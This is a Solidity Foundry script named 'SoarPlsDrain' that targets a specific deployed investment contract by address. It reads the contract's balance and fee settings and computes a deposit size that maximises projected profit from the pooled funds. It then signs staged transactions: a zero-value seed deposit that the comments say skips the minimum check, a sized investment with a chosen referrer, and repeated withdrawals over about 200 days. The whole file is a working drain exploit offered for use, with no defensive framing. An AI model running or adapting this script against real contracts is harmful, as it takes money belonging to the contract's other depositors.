// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envOr(string calldata, address) external view returns (address);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface ISoarPLS {
    function invest(address referrer, uint8 plan) external payable;
    function withdraw() external;
    function getPlanInfo(uint8 plan) external view returns (uint256,uint256,uint256,uint256,bool);
    function totalInvested() external view returns (uint256);
    function totalInvestorCount() external view returns (uint256);
    function PROJECT_FEE() external view returns (uint256);
    function INVEST_FEE() external view returns (uint256);
    function REFERRAL_PERCENT() external view returns (uint256);
    function SUSTAINABILITY_TAX() external view returns (uint256);
    function CUTOFF_STEP() external view returns (uint256);
    function WITHDRAW_COOLDOWN() external view returns (uint256);
    function getUserAmountOfDeposits(address) external view returns (uint256);
    function getUserTotalWithdrawn(address) external view returns (uint256);
    function getUserDividends(address, int8) external view returns (uint256);
}

contract SoarPlsDrain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    ISoarPLS constant SOAR = ISoarPLS(0xb29201EBB420b28Bb43052Ad58C23F43d6899F51);

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function _log(string memory k, uint256 v) internal { emit log_named_uint(k, v); }

    function run() external {
        string memory stage = vm.envOr("STAGE", string("preview"));
        uint256 bal = address(SOAR).balance;
        uint256 optimalX = bal * 10000 / 28980; // X* = P0 / 2.898; profit = 2.6108X; fees=0.28X; dust=0.0072X

        _log("chain_block", block.number);
        _log("contract_balance_wei", bal);
        _log("optimal_deposit_X_wei", optimalX);
        _log("projected_gross_profit_wei", optimalX * 26108 / 10000);
        _log("projected_fees_wei", optimalX * 2800 / 10000);
        _log("PROJECT_FEE", SOAR.PROJECT_FEE());
        _log("INVEST_FEE", SOAR.INVEST_FEE());
        _log("REFERRAL_PERCENT", SOAR.REFERRAL_PERCENT());
        _log("SUSTAINABILITY_TAX", SOAR.SUSTAINABILITY_TAX());
        _log("CUTOFF_STEP", SOAR.CUTOFF_STEP());
        _log("WITHDRAW_COOLDOWN", SOAR.WITHDRAW_COOLDOWN());
        _log("totalInvested", SOAR.totalInvested());
        _log("totalInvestorCount", SOAR.totalInvestorCount());
        (uint256 t2, uint256 p2, uint256 min2, uint256 max2, bool active2) = SOAR.getPlanInfo(2);
        _log("plan2_days", t2); _log("plan2_bps_per_day", p2); _log("plan2_active", active2 ? 1 : 0);
        _log("plan2_min_raw_unused", min2); _log("plan2_max_raw_unused", max2);

        if (_eq(stage, "preview")) {
            // read-only preflight. No key read, no broadcast.
            return;
        }
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string("NO"));
        require(_eq(confirm, "YES"), "Set CONFIRM_BROADCAST=YES to sign/broadcast");
        uint256 pk = vm.envUint("PRIVATE_KEY");

        if (_eq(stage, "seed")) {
            // Zero-value invest establishes msg.sender as a referrer-eligible depositor (no min check).
            vm.startBroadcast(pk);
            SOAR.invest(address(0), 0);
            vm.stopBroadcast();
            _log("seeded_deposits", SOAR.getUserAmountOfDeposits(vm.addr(pk)));
        } else if (_eq(stage, "invest")) {
            uint256 x = vm.envOr("INVEST_WEI", optimalX);
            address referrer = vm.envOr("REFERRER", address(0));
            require(address(SOAR).balance >= bal, "state changed");
            vm.startBroadcast(pk);
            SOAR.invest{value: x}(referrer, 2);
            vm.stopBroadcast();
            _log("invested_wei", x);
            _log("referred_to", uint256(uint160(referrer)));
        } else if (_eq(stage, "withdraw")) {
            // Repeat every >=5 days (recommended every 7 days, 28 times), then final at day 201.
            vm.startBroadcast(pk);
            SOAR.withdraw();
            vm.stopBroadcast();
            _log("total_withdrawn_after", SOAR.getUserTotalWithdrawn(vm.addr(pk)));
        } else {
            revert("STAGE must be preview|seed|invest|withdraw");
        }
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
